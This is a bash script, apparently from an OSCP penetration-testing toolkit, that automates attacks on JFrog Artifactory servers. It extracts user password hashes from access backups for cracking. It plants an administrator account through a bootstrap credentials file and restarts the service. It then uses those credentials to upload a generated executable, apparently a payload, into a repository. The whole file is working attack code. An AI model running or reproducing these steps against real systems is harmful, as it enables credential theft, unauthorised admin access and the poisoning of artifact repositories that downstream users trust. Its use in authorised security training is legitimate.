#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")
# shellcheck source=~/oscp/scripts/common/ansible.sh
source $SCRIPTDIR/ansible.sh

set_artifactory_defaults() {
    if [[ -z $artifactory_dir ]]; then
        artifactory_dir="/opt/jfrog/artifactory"
    fi
    if [[ -z $target_username ]]; then
        target_username="temp_admin"
    fi
    if [[ -z $target_password ]]; then
        target_password="password"
    fi
}

enumerate_artifactory() {
    set_artifactory_defaults
    echo "ls $artifactory_dir/var/backup/access"
}

create_hash_files_artifactory_backup() {
    local backup_file="$1"
    if [[ ! -f "$backup_file" ]]; then
        echo "Backup file $backup_file does not exist."
        return 1
    fi
    jq -r '.users[] | "\(.username) \(.password)"' "$backup_file" | while read -r username password; do
        echo "Processing user: $username"
        echo "$password" | sed -E 's/bcrypt\$//g'> "hashes.$username"
    done

}

create_bootstrap_artifactory() {
    echo "Creating bootstrap for Artifactory"
    set_artifactory_defaults
    echo "$target_username@*=$target_password" > bootstrap.creds
    generate_linux_download bootstrap.creds "$artifactory_dir/var/etc/access/bootstrap.creds"
    echo "chmod 600 $artifactory_dir/var/etc/access/bootstrap.creds"
    echo "sudo $artifactory_dir/app/bin/artifactoryctl restart"

}

upload_artifactory() {
    if [[ -z $target_filepath ]]; then
        echo "Target file path is not set."
        return 1
    fi
    if [[ -z $target_file ]]; then
        echo "Target file is not set. Creating a default one."
        create_linux_executable
        target_file="$exploit_dir/$exploit_output"
    fi
    if [[ ! -f $target_file ]]; then
        echo "Target file $target_file does not exist."        

        return 1
    fi
    echo "Uploading $target_file to Artifactory..."
    if [[ -z $target_repos ]]; then
        target_repos="generic-local"
        echo "Target repository is not set. Using default: $target_repos"
    fi    
    if [[ -z $target_url ]]; then
        target_url="http://$ip:8081/artifactory"
        echo "Target URL is not set. Using default: $target_url"
    fi
    file_md5=$(md5sum "$target_file" | awk '{print $1}')
    file_sha1=$(shasum -a 1 "$target_file" | awk '{print $1}')
    file_sha256=$(shasum -a 256 "$target_file" | awk '{print $1}')
    curl -u "$target_username:$target_password" \
        -H "X-Checksum-Md5: $file_md5" \
        -H "X-Checksum-Sha1: $file_sha1" \
        -H "X-Checksum-Sha256: $file_sha256" \
        -T "$target_file" $proxy_option "$target_url/$target_repos/$target_filepath"

}